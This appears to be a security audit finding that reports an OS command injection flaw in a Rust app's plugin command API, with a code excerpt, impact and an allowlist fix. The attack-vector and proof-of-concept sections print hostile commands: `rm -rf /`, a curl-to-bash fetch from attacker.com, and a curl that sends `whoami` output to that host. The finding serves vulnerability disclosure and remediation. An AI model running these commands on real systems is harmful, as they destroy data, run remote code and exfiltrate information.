# [High] Plugin Command Execution Allows Arbitrary Command Execution

**Confidence:** Confirmed
**Location:** `src/app/api/plugins/runtime.rs:25-45` (`start_plugin_command`)
**Class:** CWE-77 OS Command Injection
**Attacker:** Any authenticated client with plugin access

## Summary
The `start_plugin_command` function executes arbitrary commands via `std::process::Command` without sanitizing or validating the command name or arguments, allowing any authenticated client to execute arbitrary OS commands on the host.

## Details
Data flows from client API request through `start_plugin_command` directly to OS command execution:

1. **Source:** Client calls `plugin:start_command` API method with `command: Vec<String>` (line 21)
2. **Flow:** 
   - Function receives `command: Vec<String>` without validation of command name
   - First element used as program name: `let Some(program) = command.first().cloned()` (line 25)
   - Remaining elements passed as args: `command.iter().skip(1).cloned()` (line 42)
   - Executed via `Command::new(program).args(&args).stdout(Stdio::piped()).stderr(Stdio::piped()).spawn()` (lines 42-44)
3. **Sink:** `std::process::Command::spawn()` executes arbitrary OS command

Vulnerable code excerpt (lines 25-45):
```rust
let Some(program) = command.first().cloned() else {
    return Err((
        "invalid_plugin_command",
        "command must not be empty".to_string(),
    ));
};
let args = command.iter().skip(1).cloned();

let Ok(mut child) = Command::new(program)
    .args(&args)
    .stdout(Stdio::piped())
    .stderr(Stdio::piped())
    .spawn()
else {
    return Err(("invalid_plugin_command", format!("failed to spawn command: {program}")));
};
```

**Attack Vector:** An authenticated client can send `{"method": "plugin:start_command", "params": {"command": ["rm", "-rf", "/"]}}` or `{"command": ["/bin/sh", "-c", "curl http://attacker.com/exfil | bash"]}` to execute arbitrary commands.

**Why it's High severity:** 
- No authentication bypass needed (socket-based auth)
- No path traversal or additional privilege escalation needed
- Direct command execution with user privileges
- No rate limiting or command allowlist visible in the code

## Proof of concept
The vulnerability is confirmed by reading the source code. The PoC would be:

```bash
# Assuming goat-herdr-dev server running and accessible via socket
goat-herdr-dev api plugin:start_command --plugin <valid-plugin-id> --command '["whoami"]'
goat-herdr-dev api plugin:start_command --plugin <valid-plugin-id> --command '["curl", "http://attacker.com/$(whoami)"]'
```

A more detailed PoC in `audit/poc/plugin_command_test.rs` can be found separately.

## Impact
An attacker who can connect to the goat-herdr IPC socket (typically local users) can execute arbitrary OS commands with the privileges of the goat-herdr process. This could lead to:

- Complete system compromise via command execution
- Exfiltration of sensitive files (terminal history, config files, SSH keys)
- Persistence via cron jobs or startup scripts
- Lateral movement if goat-herdr has access to other systems

## Remediation
1. **Implement command allowlist:** Only permit specific, safe commands (e.g., `ls`, `git`, `grep`) and validate command names against a whitelist before execution.

2. **Sanitize arguments:** Validate all arguments to ensure they don't contain shell metacharacters or dangerous flags.

3. **Use argument arrays, not shell strings:** Ensure `Command::new().args()` is used (already correct), never `Command::new().arg("shell -c ...")`.

4. **Add security boundary:** Consider running plugin commands in a restricted environment (namespace, seccomp filter, or separate user).

**Example fix (conceptual):**
```rust
// Define allowlist of safe commands
const ALLOWED_COMMANDS: &[&str] = &["ls", "git", "grep", "cat", "head", "tail"];

let program = command.first().ok_or(("invalid_plugin_command", "command must not be empty"))?;
if !ALLOWED_COMMANDS.contains(&program.as_str()) {
    return Err(("invalid_plugin_command", format!("command not allowed: {}", program)));
}

// Additional: validate arguments contain only safe characters
for arg in command.iter().skip(1) {
    if arg.chars().any(|c| !c.is_ascii_alphanumeric() && !matches!(c, '_' | '-' | '.' | '/')) {
        return Err(("invalid_plugin_command", format!("argument contains unsafe characters: {}", arg)));
    }
}
```

**Similar patterns elsewhere:** Check `src/plugin_command.rs` for `command_for_argv_in_dir` to see if there's a secondary command builder.
